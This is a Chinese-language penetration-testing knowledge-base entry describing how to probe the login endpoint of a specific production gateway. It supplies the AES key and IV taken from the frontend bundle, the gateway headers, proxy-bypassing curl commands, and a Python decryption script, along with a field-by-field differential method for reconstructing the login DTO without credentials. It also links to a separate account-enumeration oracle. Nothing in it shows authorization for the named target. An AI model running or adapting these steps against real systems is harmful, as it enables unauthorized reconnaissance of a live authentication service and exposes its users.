# df-auth PROD 登录：字段级校验回显内部 DTO 契约

## 一句话

`POST /df-auth/auth/login` 在缺字段/字段名错误时，校验发生在**身份校验之前**，回包按缺失字段逐项给文案（而非统一"用户名或密码错误"）。因该线响应整体走 AES 信封，需先解信封再看明文。结果是：零凭据即可**逐字段差分还原登录 DTO 的字段名与必填性**，且证明口令校验根本未被执行到。

## 前置条件

- 目标为 df 线 PROD 网关（`/df-auth/*` 前缀），响应 108B 一类固定信封 = 需按该线契约解密。
- 信封参数：`AES-128-CBC-PKCS7`，`key = IV = 64xiq4pD8WQPKlG0`（从前端 bundle 现取，换构建可能失效）；头族 `M: <商户码>` / `Ct: 2` / `x-sys: 1`。
- 必须 `curl -sk --noproxy '*'` 直连（走平台代理会得到 000 / TLS EOF / 被改写，是本类目标最常见假阴性）。

## 复现步骤

### 0) 基线：先确认打的是真网关

```bash
GW='https://gw.apia3xjg.com'
curl -sk --noproxy '*' -D - -o /dev/null "$GW/df-auth/zz-<random>"
# 期望 Spring 白包（含 timestamp/status/error/path）+ x-ratelimit 头 ⇒ 路由在、handler 不存在
```

### 1) 空体打登录，观察字段级文案

```bash
curl -sk --noproxy '*' -X POST "$GW/df-auth/auth/login" \
  -H "M: $M" -H 'Ct: 2' -H 'x-sys: 1' -H 'Content-Type: application/json' \
  --data-binary '{}' -D - -o empty.bin
```

### 2) 解密响应信封

```python
import base64, json
from Crypto.Cipher import AES
KEY = b'64xiq4pD8WQPKlG0'          # = IV
ct  = base64.b64decode(open('empty.bin','rb').read())
pt  = AES.new(KEY, AES.MODE_CBC, KEY).decrypt(ct)
print(pt.rstrip(b'\x00').decode('utf-8', 'replace'))
```

判据：明文出现**具体字段名 + 必填/格式文案**（而不是统一的认证失败文案）。

### 3) 单字段差分，还原 DTO

每轮只补一个字段，其余留空，记录"哪一条文案消失 / 换成下一条"：

| 轮次 | 变更 | 期望观察 |
|---|---|---|
| 1 | 全空 | 第一个必填字段名 |
| 2 | 补第 1 个字段 | 文案切换为第 2 个字段 |
| 3 | 继续补齐 | 依次推进 |
| N | 全部字段名正确、值伪 | 落到凭据校验分支（此时才与口令相关） |

判据：字段推进顺序稳定可复现 → 契约还原成立。用**不存在的字段名**作负控，应不改变文案（说明服务端按白名单校验）。

### 4) 与账号枚举 oracle 区分

若响应出现"谷歌身份验证失败"vs"用户名或密码错误"两分支（见 kb#1155），那是**账号枚举**；本条只看"缺字段时的字段级文案"，两者不要混写。

## 常见失败原因

1. 没解密就看 108B 固定长度 → 误判"无信息"。df 线的 108B 是 CANNED 常数信封，必须先排除（见 kb#27341 五态分类器）。
2. `M` / `Ct` / `x-sys` 头缺失 → 网关层直接拦，落不到 handler。
3. 走代理 → 000/TLS EOF，误判"接口不存在"。
4. 把"字段级文案"当成"绕过登录"——它证明的是校验顺序与 DTO 泄露，不证明能登录。

## 影响边界

坐实：零凭据可还原登录接口的内部字段名与必填语义，且字段校验先于凭据校验。不坐实：口令可校验、可登录、可枚举有效账号（后者见 kb#1155）。